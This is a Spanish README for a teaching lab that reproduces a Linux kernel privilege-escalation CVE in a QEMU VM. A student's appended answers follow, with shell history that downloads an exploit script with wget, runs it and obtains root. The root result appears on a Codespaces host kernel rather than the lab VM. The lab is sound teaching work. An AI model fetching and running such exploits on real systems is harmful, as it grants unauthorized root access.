# Copy Fail Lab — CVE-2026-31431 (v2)

Devcontainer reproducible para experimentar con la vulnerabilidad **Copy Fail**
(CVE-2026-31431) en un kernel Linux 6.12 controlado dentro de QEMU.

Esta v2 incorpora todas las correcciones aprendidas en una sesión de debugging
exhaustiva: opciones de kernel necesarias para que arranque, configuración
correcta de BusyBox estático, rutas dinámicas independientes del nombre del repo,
y dependencias Ubuntu 24.04 corregidas.

---

## Inicio rápido para el estudiante

1. Abre un Codespace desde este repo.
   ```bash
   #CONFIGURACION DE EJEMPLO!!!!!!!!!!!
   apt update
   apt install gh
   
   gh api user --jq '"\(.name) → \(.email // .login)"'
   
   git config --global user.name "Jonathan E. Tito O."
   git config --global user.email "jonathantito@users.noreply.github.com"
   git config --global --add safe.directory /workspaces/copy-fail-challenge-1
   make setup
   ```
3. Configura tu identidad git:
   ```bash
   git config --global user.name "Tu Nombre"
   git config --global user.email "tu@correo.com"
   ```
4. Ejecuta:
   ```bash
   make setup    # descarga kernel + arma rootfs (~5 min)
   make qemu     # arranca la VM vulnerable
   ```

Para salir de QEMU: `Ctrl+A` luego `X`.

---

## Configuración inicial del docente (una sola vez)

### 1. Subir este repo a GitHub

```bash
cd copyfail-v2
git init && git add -A && git commit -m "initial"
git branch -M main
gh repo create TU-ORG/copy-fail-lab --public --source=. --push
```

### 2. Marcarlo como Template

GitHub → tu repo → Settings → marcar `Template repository`.

### 3. Editar `.devcontainer/devcontainer.json`

Cambia el valor `KERNEL_REPO`:
```json
"KERNEL_REPO": "TU-ORG/copy-fail-lab"
```

Commit y push.

### 4. Disparar el workflow del kernel

GitHub → Actions → `Build Vulnerable Kernel` → Run workflow.
Tarda ~25 min en los servidores de GitHub (no en tu Codespace).
Al terminar crea un Release con el `bzImage_vuln` listo para descarga.

### 5. Verificar

Tu repo → Releases → debe aparecer `kernel-v6.12-vuln` con tres archivos
adjuntos. Los estudiantes ahora pueden hacer `make setup` y descarga en 2 min.

---

## Estructura del repo

```
.
├── .devcontainer/
│   ├── Dockerfile             ← Ubuntu 24.04 + deps verificadas
│   └── devcontainer.json      ← sin rutas hardcodeadas
├── .github/workflows/
│   └── build-kernel.yml       ← compila kernel y crea Release
├── scripts/
│   ├── 00_welcome.sh
│   ├── 01_fetch_kernel.sh     ← descarga del Release
│   ├── 02_build_kernel.sh     ← fallback: compila desde fuente
│   ├── 03_build_rootfs.sh     ← BusyBox estático + initramfs
│   └── 04_run_qemu.sh
├── Makefile
└── README.md
```

---

## Comandos disponibles

| Comando | Acción |
|---|---|
| `make setup` | Descarga kernel + arma rootfs (~5 min) |
| `make qemu` | Arranca la VM vulnerable |
| `make info` | Muestra el estado del ambiente |
| `make rootfs` | Reconstruye solo el initramfs |
| `make fetch-kernel` | Solo descarga el bzImage del Release |
| `make build-kernel` | Compila kernel desde fuente (~25 min) |
| `make clean` | Borra builds (mantiene fuentes) |
| `make clean-all` | Borra todo |

---

## Recursos del CVE

- Write-up técnico: https://xint.io/blog/copy-fail-linux-distributions
- Sitio del CVE: https://copy.fail
- PoC oficial: https://github.com/theori-io/copy-fail-CVE-2026-31431

---

## Lecciones aprendidas (referencia para futuras versiones)

Esta v2 incorpora los siguientes fixes respecto a la v1:

- `hexdump` → `bsdextrautils` en Ubuntu 24.04
- `bzip2` agregado al Dockerfile (lo necesita BusyBox)
- Eliminado el `mounts` con ruta hardcodeada en `devcontainer.json`
- Todos los scripts detectan workspace con `SCRIPT_DIR` dinámico
- Kernel: agregadas opciones críticas `BINFMT_ELF`, `BINFMT_SCRIPT`, `RD_GZIP`
- Kernel: agregada dep `CRYPTO_AEAD` antes de `CRYPTO_AUTHENCESN`
- BusyBox: reemplazado `scripts/config` (no existe) por `sed`
- BusyBox: eliminado `olddefconfig` (no existe en BusyBox)
- BusyBox: deshabilitado `CONFIG_TC` (rompe compilación con kernels nuevos)
- BusyBox: forzado `CONFIG_STATIC=y` y verificado con `file`
- Workflow Actions: greps de verificación con `|| echo`, tolerantes

Respuestas 
uname -r nos ayuda a ver que tipo de version tenemos, ya que la 6.12 es la que tiene fallos
hito 1 confirmado
=== HITO 1: KERNEL VULNERABLE CONFIRMADO ===
Fecha: Mon May 11 13:39:12 UTC 2026
Hostname: copy-fail-arisuuuu010
Kernel: 6.12.0 eso me aparece al mommento de resolver el hito 1
HITO 2: EXPLOIT EXITOSO ===
Fecha: Mon May 11 13:50:33 UTC 2026
Hostname: codespaces-463af9
Identidad POST-exploit: uid=0(root) gid=0(root) groups=0(root)
Kernel: 6.8.0-1044-azure
SHA256 del exploit usado:
a567d09b15f6e4440e70c9f2aa8edec8ed59f53301952df05c719aa3911687f9  copy_fail_exp.py

--- Salida del exploit ---
# id
uid=0(root) gid=0(root) groups=0(root)
 history del qemu
 0 uname -r
   1 lsmod | grep alg
   2 id
   3 whoami
   4 cat /proc/modules | grep algif
   5 mount -t proc proc /proc
   6 # Este comando crea el archivo de evidencia directamente
   7 {
   8   echo "=== HITO 1: KERNEL VULNERABLE CONFIRMADO ==="
   9   echo "Fecha: $(date)"
  10   echo "Hostname: $(hostname)"
  11   echo "Kernel: $(uname -r)"
  12   echo "Identidad: $(id)"
  13   echo "Módulos AF_ALG:"
  14   lsmod | grep -i alg || echo "(no encontrado con lsmod, verificar /proc/modules)"
  15   echo "algif_aead en /proc/modules:"
  16   grep algif_aead /proc/modules 2>/dev/null || echo "(no encontrado)"
  17 } > /tmp/hito1.txt && cat /tmp/hito1.txt
  18 mount -t proc proc /proc
  19 {
  20   echo "=== HITO 1: KERNEL VULNERABLE CONFIRMADO ==="
  21   echo "Fecha: $(date)"
  22   echo "Hostname: $(hostname)"
  23   echo "Kernel: $(uname -r)"
  24   echo "Identidad: $(id)"
  25 } > /tmp/hito1.txt && cat /tmp/hito1.txt
  26 # Si la VM tiene conectividad (requiere -net en QEMU):
  27 wget https://copy.fail/exp -O copy_fail_exp.py
  28 # O crea el archivo manualmente pegando el contenido
  29 vi copy_fail_exp.py
  30 wget https://copy.fail/exp -O copy_fail_exp.py
  31 # Dentro de la VM, como usuario student (sin root)
  32 id   # confirma que eres student
  33 python3 copy_fail_exp.py
  34 # Si el exploit funciona, deberías ver algo como:
  35 # uid=0(root) gid=1001(student) groups=1001(student)
  36 id   # ahora deberías ser root
  37 # Si la VM tiene conectividad (requiere -net en QEMU):
  38 wget https://copy.fail/exp -O copy_fail_exp.py
  39 # O crea el archivo manualmente pegando el contenido
  40 vi copy_fail_exp.py
  41 ls
  42 id
  43 python3 copy_fail_exp.py
  44 :wq
  45 echo "=== HITO 1: KERNEL VULNERABLE CONFIRMADO ==="
  46 echo "Fecha: $(date)"
  47 echo "Hostname: $(hostname)"
  48 echo "Kernel: $(uname -r)"
  49 echo "Identidad: $(id)"
  50 echo "Módulos AF_ALG:"
  51 lsmod | grep -i alg || echo "(no encontrado con lsmod, verificar /proc/modules)"
  52 echo "algif_aead en /proc/modules:"
  53 grep algif_aead /proc/modules 2>/dev/null || echo "(no encontrado)"
  54 ls -la /
  55 echo "=== HITO 1: KERNEL VULNERABLE CONFIRMADO ===" > /root/hito1.txt \
  56 && echo "Fecha: $(date)" >> /root/hito1.txt \
  57 && echo "Hostname: $(hostname)" >> /root/hito1.txt \
  58 && echo "Kernel: $(uname -r)" >> /root/hito1.txt \
  59 && echo "Identidad: $(id)" >> /root/hito1.txt \
  60 && echo "Módulos AF_ALG:" >> /root/hito1.txt \
  61 && lsmod | grep -i alg >> /root/hito1.txt || echo "(no encontrado con lsmod, verificar /proc/modules)" >> /root/hito1\
  62 && echo "algif_aead en /proc/modules:" >> /root/hito1.txt \
  63 && grep algif_aead /proc/modules 2>/dev/null >> /root/hito1.txt || echo "(no encontrado)" >> /root/hito1.txt \
  64 && cat /root/hito1.txt
  65 echo "=== HITO 1: KERNEL VULNERABLE CONFIRMADO ===" > /root/hito1.txt && echo "Fecha: $(date)" >> /root/hito1.txt && t
  66 git add evidence/hito1_vuln_confirmed.txt
  67 git commit -m "hito-1: kernel vulnerable confirmado - $(date +%Y-%m-%dT%H:%M)"
  68 git tag -a hito-1 -m "Kernel vulnerable corriendo, algif_aead confirmado"
  69 git push origin main --tags
  70 vi copy_fail_exp.py
  71 id
  72 python3 copy_fail_exp.py
  73 wget https://repo.anaconda.com/miniconda/Miniconda3-latest-Linux-x86_64.sh
  74 history

  bashhh hito 2
 1  # Este comando crea el archivo de evidencia directamente
    2  {   echo "=== HITO 1: KERNEL VULNERABLE CONFIRMADO ===";   echo "Fecha: $(date)";   echo "Hostname: $(hostname)";   echo "Kernel: $(uname -r)";   echo "Identidad: $(id)";   echo "Módulos AF_ALG:";   lsmod | grep -i alg || echo "(no encontrado con lsmod, verificar /proc/modules)";   echo "algif_aead en /proc/modules:";   grep algif_aead /proc/modules 2>/dev/null || echo "(no encontrado)"; } > /tmp/hito1.txt && cat /tmp/hito1.txt
    3  wget https://copy.fail/exp -O copy_fail_exp.py
    4  vi copy_fail_exp.py
    5  id
    6  python3 copy_fail_exp.py
    7  history